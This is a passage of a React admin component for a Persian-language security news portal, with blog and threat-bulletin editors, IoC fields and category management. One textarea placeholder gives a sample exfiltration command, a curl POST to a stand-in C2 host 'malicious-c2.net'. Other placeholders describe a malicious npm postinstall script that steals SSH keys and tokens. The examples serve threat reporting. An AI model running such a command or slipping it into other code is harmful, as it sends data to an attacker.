                    className="w-full h-[560px] admin-canvas border admin-border rounded-xl p-4 admin-ink font-mono text-xs leading-relaxed focus:admin-accent-border focus:outline-none scrollbar-thin scrollbar-thumb-slate-800"
                  />
                </div>

                <div className="space-y-1.5 flex flex-col">
                  <div className="flex items-center justify-between text-[11px] admin-muted font-mono px-1">
                    <span className="flex items-center gap-1.5 admin-accent">
                      <Sparkles className="w-3 h-3" />
                      <span>پیش‌نمایش زنده و رندر امن (Live Preview)</span>
                    </span>
                    <span>به‌روزرسانی همگام</span>
                  </div>
                  <div className="w-full h-[560px] overflow-y-auto admin-canvas border admin-border rounded-xl p-5 scrollbar-thin scrollbar-thumb-slate-800">
                    <MarkdownPreview theme={portalTheme} markdown={editingBlog.bodyMarkdown || ""} />
                  </div>
                </div>
              </div>
            )}

            {editorViewMode === "edit" && (
              <div className="space-y-1.5">
                <textarea
                  rows={24}
                  required
                  value={editingBlog.bodyMarkdown || ""}
                  onChange={(e) =>
                    setEditingBlog({ ...editingBlog, bodyMarkdown: e.target.value })
                  }
                  placeholder="## ۱. بررسی معماری حفاظتی&#10;&#10;متن فنی مقاله را به صورت Markdown وارد نمایید..."
                  className="w-full h-[600px] admin-canvas border admin-border rounded-xl p-4 admin-ink font-mono text-xs leading-relaxed focus:admin-accent-border focus:outline-none"
                />
              </div>
            )}

            {editorViewMode === "preview" && (
              <div className="w-full min-h-[500px] admin-canvas border admin-border rounded-xl p-6">
                <MarkdownPreview theme={portalTheme} markdown={editingBlog.bodyMarkdown || ""} />
              </div>
            )}
          </div>

          {/* Bottom Actions Bar */}
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 pt-4 border-t admin-border">
            <div className="text-xs admin-muted flex items-center gap-2">
              <CheckCircle2 className="w-4 h-4 admin-accent" />
              <span>محتوا با ساختار جدید <strong className="admin-ink">متادیتا + bodyMarkdown</strong> ذخیره خواهد شد.</span>
            </div>

            <div className="flex items-center gap-3">
              <button
                type="button"
                onClick={() => setEditingBlog(null)}
                className="px-4 py-2.5 rounded-xl admin-soft hover:admin-soft admin-muted font-bold cursor-pointer"
              >
                انصراف
              </button>
              <button
                type="submit"
                disabled={saving}
                className="flex items-center gap-2 px-6 py-2.5 rounded-xl admin-primary hover:admin-primary admin-ink font-bold cursor-pointer shadow-lg shadow-emerald-950/40"
              >
                <Save className="w-4 h-4" />
                <span>{saving ? "در حال ذخیره و پردازش در سرور..." : "ذخیره و انتشار مقاله وبلاگ"}</span>
              </button>
            </div>
          </div>
        </form>
      </div>
    );
  }

  // ============================================================================
  // RENDER: SECURITY NEWS ARTICLE EDITOR FORM (v2 Markdown & Live Preview)
  // ============================================================================
  if (editingNews) {
    const newsMarkdownText = editingNews.bodyMarkdown || "";
    const newsWordCount = newsMarkdownText.trim() ? newsMarkdownText.trim().split(/\s+/).length : 0;
    const newsCharCount = newsMarkdownText.length;
    const newsEstimatedMinutes = Math.max(1, Math.ceil(newsWordCount / 180));

    return (
      <div className="rounded-2xl admin-surface border admin-border p-6 space-y-6">
        {/* Editor Top Bar */}
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 border-b admin-border pb-4">
          <div className="space-y-1">
            <div className="flex items-center gap-2.5">
              <Radio className="w-5 h-5 text-rose-400" />
              <h2 className="text-base font-extrabold admin-ink">
                ویرایشگر گزارش‌های خبری و بولتن رادار تهدیدات (معماری مدرن Markdown)
              </h2>
              <span className="px-2 py-0.5 rounded-full bg-rose-500/20 text-rose-300 font-mono text-[10px] font-bold border border-rose-500/30">
                Threat Radar v2.0
              </span>
            </div>
            <p className="text-xs admin-muted">
              ویرایش گزارش فوری با فرمت یکپارچه متادیتا و متن Markdown و ارسال به اندپوینت استاندارد <code className="text-rose-400 font-mono text-[11px]">upsert_content</code>
            </p>
          </div>

          <div className="flex items-center gap-2">
            {/* View Mode Switcher */}
            <div className="flex items-center p-1 rounded-xl admin-canvas border admin-border text-xs">
              <button
                type="button"
                onClick={() => setEditorViewMode("split")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "split"
                    ? "bg-rose-500 admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="نمای همزمان ادیتور و پیش‌نمایش"
              >
                <Columns className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">نمای دوگانه</span>
              </button>
              <button
                type="button"
                onClick={() => setEditorViewMode("edit")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "edit"
                    ? "bg-rose-500 admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="فقط ویرایشگر متنی"
              >
                <Edit3 className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">ویرایشگر</span>
              </button>
              <button
                type="button"
                onClick={() => setEditorViewMode("preview")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "preview"
                    ? "bg-rose-500 admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="فقط پیش‌نمایش زنده"
              >
                <Eye className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">پیش‌نمایش</span>
              </button>
            </div>

            <button
              onClick={() => setEditingNews(null)}
              className="flex items-center gap-1.5 px-3 py-2 rounded-xl admin-soft hover:admin-soft admin-muted text-xs font-bold cursor-pointer"
            >
              <X className="w-4 h-4" />
              <span>انصراف</span>
            </button>
          </div>
        </div>

        <form onSubmit={handleSaveNews} className="space-y-6 text-xs">
          {/* Metadata Card */}
          <div className="rounded-2xl admin-canvas border admin-border p-5 space-y-4">
            <div className="flex items-center justify-between border-b admin-border pb-3">
              <span className="text-xs font-extrabold admin-ink flex items-center gap-2">
                <Tag className="w-4 h-4 text-rose-400" />
                <span>شناسنامه و متادیتای گزارش رادار</span>
              </span>
              <span className="text-[11px] admin-muted font-mono">
                slug: /{editingNews.slug || "..."}
              </span>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
              <div className="md:col-span-2 space-y-1.5">
                <label className="font-bold admin-muted block">تیتر اصلی خبر یا بولتن امنیتی *</label>
                <input
                  type="text"
                  required
                  value={editingNews.title}
                  onChange={(e) => setEditingNews({ ...editingNews, title: e.target.value })}
                  placeholder="مثال: هشدار فوری: کشف پکیج مسموم در NPM..."
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink font-bold focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">سطح شدت خطر (Severity)</label>
                <select
                  value={editingNews.severity}
                  onChange={(e) =>
                    setEditingNews({
                      ...editingNews,
                      severity: e.target.value as NewsArticle["severity"],
                    })
                  }
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 text-rose-400 font-bold focus:border-rose-500 focus:outline-none"
                >
                  <option value="CRITICAL">بحرانی (CRITICAL)</option>
                  <option value="HIGH">شدت بالا (HIGH)</option>
                  <option value="MEDIUM">متوسط (MEDIUM)</option>
                  <option value="INFO">اطلاع‌رسانی (INFO)</option>
                </select>
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">زمان تخمینی مطالعه (دقیقه)</label>
                <input
                  type="number"
                  name="readTimeMinutes"
                  min={1}
                  max={999}
                  required
                  dir="ltr"
                  value={editingNews.readTimeMinutes ?? parseReadTimeMinutes(editingNews.readTime, 5)}
                  onChange={(e) => {
                    const raw = e.target.value;
                    const minutes = raw ? Math.min(999, Math.max(1, Number(raw))) : undefined;
                    setEditingNews({ ...editingNews, readTime: minutes ? `${minutes} دقیقه` : "", readTimeMinutes: minutes });
                  }}
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="md:col-span-2 space-y-1.5">
                <label className="font-bold admin-muted block">لید / زیرعنوان خبر (Subtitle)</label>
                <input
                  type="text"
                  value={editingNews.subtitle || ""}
                  onChange={(e) => setEditingNews({ ...editingNews, subtitle: e.target.value })}
                  placeholder="حمله زنجیره تامین گسترده علیه توسعه‌دهندگان جاوااسکریپت..."
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">دسته‌بندی خبر امنیت *</label>
                <select
                  value={editingNews.category}
                  onChange={(e) => {
                    const selCat = categories.find((c) => c.name === e.target.value);
                    setEditingNews({
                      ...editingNews,
                      category: e.target.value,
                      categoryLabel: e.target.value,
                      categoryId: selCat?.slug || editingNews.categoryId,
                    });
                  }}
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:border-rose-500 focus:outline-none"
                >
                  {categories
                    .filter((c) => c.targetType === "all" || c.targetType === "news")
                    .map((c) => (
                      <option key={c.id} value={c.name}>
                        {c.name}
                      </option>
                    ))}
                </select>
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">نامک آدرس مستقیم (URL Slug)</label>
                <input
                  type="text"
                  value={editingNews.slug}
                  onChange={(e) => setEditingNews({ ...editingNews, slug: e.target.value })}
                  dir="ltr"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-accent font-mono text-left focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">منبع اولیه خبر / CERT</label>
                <input
                  type="text"
                  value={editingNews.source}
                  onChange={(e) => setEditingNews({ ...editingNews, source: e.target.value })}
                  placeholder="مثال: BleepingComputer / Roham CERT"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">شناسه‌های CVE یا اکسپلویت</label>
                <input
                  type="text"
                  value={(editingNews.cveIds || []).join(", ")}
                  onChange={(e) =>
                    setEditingNews({
                      ...editingNews,
                      cveIds: e.target.value.split(",").map((s) => s.trim()).filter(Boolean),
                    })
                  }
                  dir="ltr"
                  placeholder="CVE-2026-1234, CVE-2026-5678"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 text-rose-400 font-mono text-left focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="md:col-span-3 space-y-1.5">
                <label className="font-bold admin-muted block">
                  تگ‌ها و کلیدواژه‌ها (جداشده با کاما انگلیسی ,)
                </label>
                <input
                  type="text"
                  value={(editingNews.tags || editingNews.keywords || []).join(", ")}
                  onChange={(e) => {
                    const items = e.target.value.split(",").map((s) => s.trim()).filter(Boolean);
                    setEditingNews({
                      ...editingNews,
                      tags: items,
                      keywords: items,
                    });
                  }}
                  dir="ltr"
                  placeholder="SupplyChain, NPM, SSH_Keys, GitHub_Token"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-accent font-mono text-left focus:border-rose-500 focus:outline-none"
                />
              </div>
            </div>

            {/* Toggles */}
            <div className="flex flex-wrap items-center gap-6 pt-3 border-t admin-border">
              <label className="flex items-center gap-2 cursor-pointer">
                <input
                  type="checkbox"
                  checked={editingNews.status === "published"}
                  onChange={(e) =>
                    setEditingNews({
                      ...editingNews,
                      status: e.target.checked ? "published" : "draft",
                    })
                  }
                  className="w-4 h-4 accent-emerald-500 rounded"
                />
                <span className="font-bold admin-ink">
                  انتشار عمومی در رادار تهدیدات (Published)
                </span>
              </label>

              <label className="flex items-center gap-2 cursor-pointer">
                <input
                  type="checkbox"
                  checked={editingNews.isBreaking}
                  onChange={(e) =>
                    setEditingNews({ ...editingNews, isBreaking: e.target.checked })
                  }
                  className="w-4 h-4 accent-rose-500 rounded"
                />
                <span className="font-bold text-rose-400 flex items-center gap-1">
                  <Flame className="w-3.5 h-3.5" />
                  <span>نمایش در نوار خبر فوری بالای رادار (Breaking Alert)</span>
                </span>
              </label>
            </div>

            {/* Summary & Highlights */}
            <div className="grid grid-cols-1 md:grid-cols-2 gap-4 pt-2">
              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">
                  خلاصه اصلی بولتن خبری *
                </label>
                <textarea
                  rows={3}
                  required
                  value={editingNews.summary}
                  onChange={(e) => setEditingNews({ ...editingNews, summary: e.target.value })}
                  placeholder="بسته مخرب کلیدهای SSH و توکن‌های گیت‌هاب را به سرور C2 ارسال می‌کند..."
                  className="w-full admin-surface border admin-border rounded-xl p-3 admin-ink leading-relaxed focus:border-rose-500 focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold text-rose-400 block">
                  نکات کلیدی خبر (Highlights — هر خط یک مورد)
                </label>
                <textarea
                  rows={3}
                  value={(editingNews.keyHighlights || []).join("\n")}
                  onChange={(e) => {
                    const keyHighlights = e.target.value.split("\n");
                    setEditingNews({ ...editingNews, keyHighlights, tldr: keyHighlights });
                  }}
                  placeholder="حمله از طریق اسکریپت postinstall پکیج آغاز می‌شود.&#10;سرور فرماندهی در هلند مستقر شده است."
                  className="w-full admin-surface border admin-border rounded-xl p-3 admin-ink leading-relaxed focus:border-rose-500 focus:outline-none"
                />
              </div>
            </div>

            {/* IoCs List Editor */}
            <div className="space-y-2 pt-2 border-t admin-border">
              <div className="flex items-center justify-between">
                <label className="font-bold text-rose-400 flex items-center gap-1.5">
                  <AlertTriangle className="w-4 h-4" />
                  <span>شاخص‌های آلودگی امنیتی (IoCs)</span>
                </label>
                <button
                  type="button"
                  onClick={() =>
                    setEditingNews({
                      ...editingNews,
                      iocs: [
                        ...(editingNews.iocs || []),
                        { type: "Domain/IP", value: "", description: "" },
                      ],
                    })
                  }
                  className="admin-accent hover:admin-accent flex items-center gap-1 font-bold text-xs cursor-pointer"
                >
                  <PlusCircle className="w-3.5 h-3.5" />
                  <span>افزودن IoC جدید</span>
                </button>
              </div>

              {(editingNews.iocs || []).map((ioc, iIdx) => (
                <div
                  key={iIdx}
                  className="flex flex-col sm:flex-row items-center gap-2 admin-surface p-2.5 rounded-xl border admin-border"
                >
                  <input
                    type="text"
                    value={ioc.type}
                    onChange={(e) => {
                      const next = [...(editingNews.iocs || [])];
                      next[iIdx] = { ...ioc, type: e.target.value };
                      setEditingNews({ ...editingNews, iocs: next });
                    }}
                    placeholder="نوع (Domain, SHA-256)"
                    dir="ltr"
                    className="w-full sm:w-32 admin-canvas border admin-border rounded-lg px-2.5 py-1.5 admin-accent font-mono text-xs text-left"
                  />
                  <input
                    type="text"
                    value={ioc.value}
                    onChange={(e) => {
                      const next = [...(editingNews.iocs || [])];
                      next[iIdx] = { ...ioc, value: e.target.value };
                      setEditingNews({ ...editingNews, iocs: next });
                    }}
                    placeholder="مقدار شاخص (مثال: malicious-c2.net)"
                    dir="ltr"
                    className="w-full sm:flex-1 admin-canvas border admin-border rounded-lg px-2.5 py-1.5 text-amber-300 font-mono text-xs text-left"
                  />
                  <input
                    type="text"
                    value={ioc.description}
                    onChange={(e) => {
                      const next = [...(editingNews.iocs || [])];
                      next[iIdx] = { ...ioc, description: e.target.value };
                      setEditingNews({ ...editingNews, iocs: next });
                    }}
                    placeholder="توضیحات..."
                    className="w-full sm:w-48 admin-canvas border admin-border rounded-lg px-2.5 py-2.5 admin-muted text-xs"
                  />
                  <button
                    type="button"
                    onClick={() =>
                      setEditingNews({
                        ...editingNews,
                        iocs: (editingNews.iocs || []).filter((_, i) => i !== iIdx),
                      })
                    }
                    className="text-rose-400 hover:text-rose-300 p-1 cursor-pointer"
                    title="حذف"
                  >
                    <Trash2 className="w-3.5 h-3.5" />
                  </button>
                </div>
              ))}
            </div>
          </div>

          {/* Core Markdown Workspace Container */}
          <div className="space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex items-center gap-2">
                <span className="text-sm font-extrabold admin-ink">
                  متن و تحلیل تفصیلی خبر (Markdown Body)
                </span>
                <span className="text-[11px] font-mono admin-muted">
                  {newsWordCount} کلمه · {newsCharCount} کاراکتر · مطالعه حدود {newsEstimatedMinutes} دقیقه
                </span>
              </div>

              {/* Fast Markdown Toolbar */}
              <div className="flex flex-wrap items-center gap-1.5 admin-canvas p-1.5 rounded-xl border admin-border text-xs">
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("h2", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="تیتر سطح ۲"
                >
                  ## تیتر ۲
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("h3", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="تیتر سطح ۳"
                >
                  ### تیتر ۳
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("bold", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="متن ضخیم"
                >
                  Bold
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("code_inline", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent font-mono text-[11px] cursor-pointer"
                  title="کد درون‌خطی"
                >
                  `Code`
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("code_block", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent font-mono text-[11px] flex items-center gap-1 cursor-pointer"
                  title="بلاک کد اسکریپت"
                >
                  <Terminal className="w-3 h-3" />
                  <span>```Code</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("table", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted flex items-center gap-1 cursor-pointer"
                  title="جدول داده"
                >
                  <TableIcon className="w-3 h-3" />
                  <span>جدول</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("callout", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft text-amber-400 flex items-center gap-1 cursor-pointer"
                  title="کال‌اوت و هشدار امنیتی"
                >
                  <AlertTriangle className="w-3 h-3" />
                  <span>هشدار</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("bullet", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted cursor-pointer"
                  title="لیست گلوله‌ای"
                >
                  • لیست
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("numbered", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted cursor-pointer"
                  title="لیست شماره‌دار"
                >
                  ۱. شماره‌دار
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("link", "news")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent flex items-center gap-1 cursor-pointer"
                  title="پیوند و لینک"
                >
                  <Link2 className="w-3 h-3" />
                  <span>لینک</span>
                </button>
              </div>
            </div>

            {/* View Mode Layout */}
            {editorViewMode === "split" && (
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
                <div className="space-y-1.5 flex flex-col">
                  <div className="flex items-center justify-between text-[11px] admin-muted font-mono px-1">
                    <span>ویرایشگر Markdown خبر</span>
                    <span>خطوط باز و فاصله‌گذاری استاندارد</span>
                  </div>
                  <textarea
                    rows={20}
                    required
                    value={editingNews.bodyMarkdown || ""}
                    onChange={(e) =>
                      setEditingNews({ ...editingNews, bodyMarkdown: e.target.value })
                    }
                    placeholder="## جزئیات بسته مخرب&#10;&#10;حمله از طریق اسکریپت postinstall آغاز می‌شود...&#10;&#10;```bash&#10;curl -s -X POST https://malicious-c2.net/drop&#10;```"
                    className="w-full h-[520px] admin-canvas border admin-border rounded-xl p-4 admin-ink font-mono text-xs leading-relaxed focus:border-rose-500 focus:outline-none scrollbar-thin scrollbar-thumb-slate-800"
                  />
                </div>

                <div className="space-y-1.5 flex flex-col">
                  <div className="flex items-center justify-between text-[11px] admin-muted font-mono px-1">
                    <span className="flex items-center gap-1.5 text-rose-400">
                      <Sparkles className="w-3 h-3" />
                      <span>پیش‌نمایش زنده و رندر امن (Live Preview)</span>
                    </span>
                    <span>به‌روزرسانی همگام</span>
                  </div>
                  <div className="w-full h-[520px] overflow-y-auto admin-canvas border admin-border rounded-xl p-5 scrollbar-thin scrollbar-thumb-slate-800">
                    <MarkdownPreview theme={portalTheme} markdown={editingNews.bodyMarkdown || ""} />
                  </div>
                </div>
              </div>
            )}

            {editorViewMode === "edit" && (
              <div className="space-y-1.5">
                <textarea
                  rows={22}
                  required
                  value={editingNews.bodyMarkdown || ""}
                  onChange={(e) =>
                    setEditingNews({ ...editingNews, bodyMarkdown: e.target.value })
                  }
                  placeholder="## جزئیات بسته مخرب&#10;&#10;حمله از طریق اسکریپت postinstall آغاز می‌شود..."
                  className="w-full h-[560px] admin-canvas border admin-border rounded-xl p-4 admin-ink font-mono text-xs leading-relaxed focus:border-rose-500 focus:outline-none"
                />
              </div>
            )}

            {editorViewMode === "preview" && (
              <div className="w-full min-h-[500px] admin-canvas border admin-border rounded-xl p-6">
                <MarkdownPreview theme={portalTheme} markdown={editingNews.bodyMarkdown || ""} />
              </div>
            )}
          </div>

          {/* Bottom Actions Bar */}
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 pt-4 border-t admin-border">
            <div className="text-xs admin-muted flex items-center gap-2">
              <CheckCircle2 className="w-4 h-4 text-rose-400" />
              <span>محتوا با ساختار جدید <strong className="admin-ink">متادیتا + bodyMarkdown</strong> در رادار ذخیره خواهد شد.</span>
            </div>

            <div className="flex items-center gap-3">
              <button
                type="button"
                onClick={() => setEditingNews(null)}
                className="px-4 py-2.5 rounded-xl admin-soft hover:admin-soft admin-muted font-bold cursor-pointer"
              >
                انصراف
              </button>
              <button
                type="submit"
                disabled={saving}
                className="flex items-center gap-2 px-6 py-2.5 rounded-xl bg-rose-600 hover:bg-rose-500 admin-ink font-bold cursor-pointer shadow-lg shadow-rose-950/40"
              >
                <Save className="w-4 h-4" />
                <span>{saving ? "در حال ذخیره در دیتابیس..." : "ذخیره و انتشار در رادار خبری"}</span>
              </button>
            </div>
          </div>
        </form>
      </div>
    );
  }

  // ============================================================================
  // RENDER: MAIN CMS DASHBOARD (BLOG & NEWS LISTS)
  // ============================================================================
  return (
    <div className="space-y-6">
      {feedback && (
        <div
          className={`p-4 rounded-2xl border flex items-center justify-between text-xs font-bold ${
            feedback.type === "success"
              ? "admin-accent-soft admin-accent-border admin-accent"
              : "bg-rose-950/60 border-rose-500/40 text-rose-300"
          }`}
        >
          <div className="flex items-center gap-2">
            {feedback.type === "success" ? (
              <CheckCircle2 className="w-4 h-4 admin-accent" />
            ) : (
              <AlertCircle className="w-4 h-4 text-rose-400" />
            )}
            <span>{feedback.text}</span>
          </div>
          <button onClick={() => setFeedback(null)}>
            <X className="w-4 h-4" />
          </button>
        </div>
      )}

      {/* CMS Header & Sub-tab Switcher */}
      <div className="rounded-2xl admin-surface border admin-border p-5 sm:p-6 flex flex-col lg:flex-row lg:items-center justify-between gap-4 shadow-xs">
        <div className="space-y-1">
          <h2 className="text-base sm:text-lg font-extrabold admin-ink flex items-center gap-2">
            <FileText className="w-5 h-5 admin-accent" />
            <span>مقالات و اخبار</span>
          </h2>
          <p className="text-xs admin-muted leading-relaxed">
            پیش‌نویس‌ها را ویرایش کنید و مطالب آماده را منتشر کنید.
          </p>
        </div>

        <div className="flex flex-wrap items-center gap-2.5 shrink-0">
          <div className="flex flex-wrap items-center p-1 rounded-xl admin-soft admin-canvas border admin-border text-xs gap-1">
            <button
              onClick={() => setCmsSubTab("blog")}
              className={`px-3.5 py-2 rounded-lg font-bold transition-colors cursor-pointer flex items-center gap-1.5 ${
                cmsSubTab === "blog"
                  ? "admin-primary admin-ink shadow-xs"
                  : "admin-muted hover:admin-ink"
              }`}
            >
              <FileText className="w-3.5 h-3.5" />
              <span>مقالات وبلاگ ({blogPosts.length})</span>
            </button>
            <button
              onClick={() => setCmsSubTab("news")}
              className={`px-3.5 py-2 rounded-lg font-bold transition-colors cursor-pointer flex items-center gap-1.5 ${
                cmsSubTab === "news"
                  ? "admin-primary admin-ink shadow-xs"
                  : "admin-muted hover:admin-ink"
              }`}
            >
              <Radio className="w-3.5 h-3.5" />
              <span>اخبار امنیت ({newsArticles.length})</span>
            </button>
            <button
              onClick={() => setCmsSubTab("categories")}
              className={`px-3.5 py-2 rounded-lg font-bold transition-colors cursor-pointer flex items-center gap-1.5 ${
                cmsSubTab === "categories"
                  ? "admin-primary admin-ink shadow-xs"
                  : "admin-muted hover:admin-ink"
              }`}
            >
              <FolderTree className="w-3.5 h-3.5" />
              <span>دسته‌بندی‌ها ({categories.length})</span>
            </button>
          </div>

          {cmsSubTab === "blog" && (
            <button
              onClick={handleStartNewBlog}
              className="flex items-center gap-1.5 px-4 py-2.5 rounded-xl admin-primary hover:admin-primary admin-ink text-xs font-bold transition-colors cursor-pointer shadow-xs"
            >
              <Plus className="w-4 h-4" />
              <span>نوشتن مقاله جدید</span>
            </button>
          )}

          {cmsSubTab === "news" && (
            <button
              onClick={handleStartNewNews}
              className="flex items-center gap-1.5 px-4 py-2.5 rounded-xl admin-primary hover:admin-primary admin-ink text-xs font-bold transition-colors cursor-pointer shadow-xs"
            >
              <Plus className="w-4 h-4" />
              <span>نوشتن خبر جدید</span>
            </button>
          )}

          {cmsSubTab === "categories" && (
            <button
              onClick={handleStartNewCategory}
              className="flex items-center gap-1.5 px-4 py-2.5 rounded-xl admin-primary hover:admin-primary admin-ink text-xs font-bold transition-colors cursor-pointer shadow-xs"
            >
              <Plus className="w-4 h-4" />
              <span>ایجاد دسته‌بندی جدید</span>
            </button>
          )}

          <button
            onClick={handleResetAllDefaults}
            className="p-2.5 rounded-xl admin-surface admin-canvas border admin-border hover:admin-border admin-muted hover:admin-ink text-xs cursor-pointer"
            title="بازنشانی محتوای پیش‌فرض"
          >
            <RotateCcw className="w-4 h-4" />
          </button>
        </div>
      </div>

      {/* Sub-tab 0: Categories Management */}
      {cmsSubTab === "categories" && (
        <div className="space-y-4">
          {/* Header Banner */}
          <div className="p-5 rounded-2xl admin-surface border admin-border flex flex-col sm:flex-row sm:items-center justify-between gap-4">
            <div className="space-y-1">
              <h3 className="text-sm font-bold admin-ink flex items-center gap-2">
                <FolderTree className="w-4 h-4 admin-accent" />
                <span>لیست دسته‌بندی‌های رسمی مقالات و اخبار</span>
              </h3>
              <p className="text-xs admin-muted">
                دسته‌بندی‌های زیر در تمام فرم‌های ثبت پست و فیلترهای وبلاگ و اخبار امنیت نمایش داده می‌شوند.
              </p>
            </div>
            <button
              onClick={handleStartNewCategory}
              className="px-4 py-2 rounded-xl admin-primary hover:admin-primary admin-ink text-xs font-bold flex items-center gap-1.5 cursor-pointer self-start sm:self-auto"
            >
              <Plus className="w-4 h-4" />
              <span>افزودن دسته‌بندی جدید</span>
            </button>
          </div>

          {/* Categories Grid */}
          <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
            {categories.map((cat) => {
              const blogCount = blogPosts.filter(
                (p) => p.category === cat.name || p.categoryId === cat.slug
              ).length;
              const newsCount = newsArticles.filter(
                (n) => n.category === cat.name || n.categoryId === cat.slug
              ).length;

              return (
                <div
                  key={cat.id}
                  className="p-5 rounded-2xl admin-surface border admin-border space-y-3 shadow-xs"
                >
                  <div className="flex items-start justify-between gap-3">
                    <div className="space-y-1 min-w-0">
                      <div className="flex items-center gap-2 flex-wrap">
                        <span className="font-extrabold text-sm admin-ink">
                          {cat.name}
                        </span>
                        <span className="font-mono text-[11px] px-2 py-0.5 rounded-md admin-soft admin-muted">
                          {cat.slug}
                        </span>
                        <span
                          className={`text-[10px] px-2 py-0.5 rounded-md font-bold ${
                            cat.targetType === "blog"
                              ? "admin-accent-soft admin-accent border admin-accent-border"
                              : cat.targetType === "news"
                              ? "bg-rose-500/10 text-rose-600 dark:text-rose-400 border border-rose-500/30"
                              : "admin-accent-soft admin-accent border admin-accent-border"
                          }`}
                        >
                          {cat.targetType === "blog"
                            ? "فقط وبلاگ"
                            : cat.targetType === "news"
                            ? "فقط اخبار"
                            : "عمومی (وبلاگ + اخبار)"}
                        </span>
                      </div>
                      {cat.description && (
                        <p className="text-xs admin-muted leading-relaxed">
                          {cat.description}
                        </p>
                      )}
                    </div>

                    <div className="flex items-center gap-1.5 shrink-0">
                      <button
                        onClick={() => {
                          setEditingCategory(cat);
                          setIsNewCategoryModal(true);
                        }}
                        className="p-2 rounded-xl admin-soft hover:admin-soft admin-ink transition-colors cursor-pointer"
                        title="ویرایش دسته‌بندی"
                      >
                        <Edit3 className="w-3.5 h-3.5" />
                      </button>
                      <button
                        onClick={() => handleDeleteCategory(cat.id)}
                        className="p-2 rounded-xl bg-rose-50 dark:bg-rose-950/40 hover:bg-rose-100 dark:hover:bg-rose-900/60 text-rose-600 dark:text-rose-400 transition-colors cursor-pointer border border-rose-200 dark:border-rose-900/40"
                        title="حذف دسته‌بندی"
                      >
                        <Trash2 className="w-3.5 h-3.5" />
                      </button>
                    </div>
                  </div>

                  <div className="pt-3 border-t admin-border flex items-center justify-between text-xs admin-muted">
                    <div className="flex items-center gap-3">
                      <span>مقالات وبلاگ: <strong className="admin-ink font-bold">{blogCount}</strong></span>
                      <span>·</span>
                      <span>اخبار امنیت: <strong className="admin-ink font-bold">{newsCount}</strong></span>
                    </div>
                    <span className="text-[11px] font-mono admin-accent">
                      فعال در سیستم
                    </span>
                  </div>
                </div>
              );
            })}
          </div>

          {/* Edit/Create Category Modal */}
          {isNewCategoryModal && editingCategory && (
            <div
              className="fixed inset-0 z-50 bg-black/75 backdrop-blur-sm flex items-center justify-center p-4 animate-in fade-in duration-200"
              onClick={() => setIsNewCategoryModal(false)}
            >
              <div
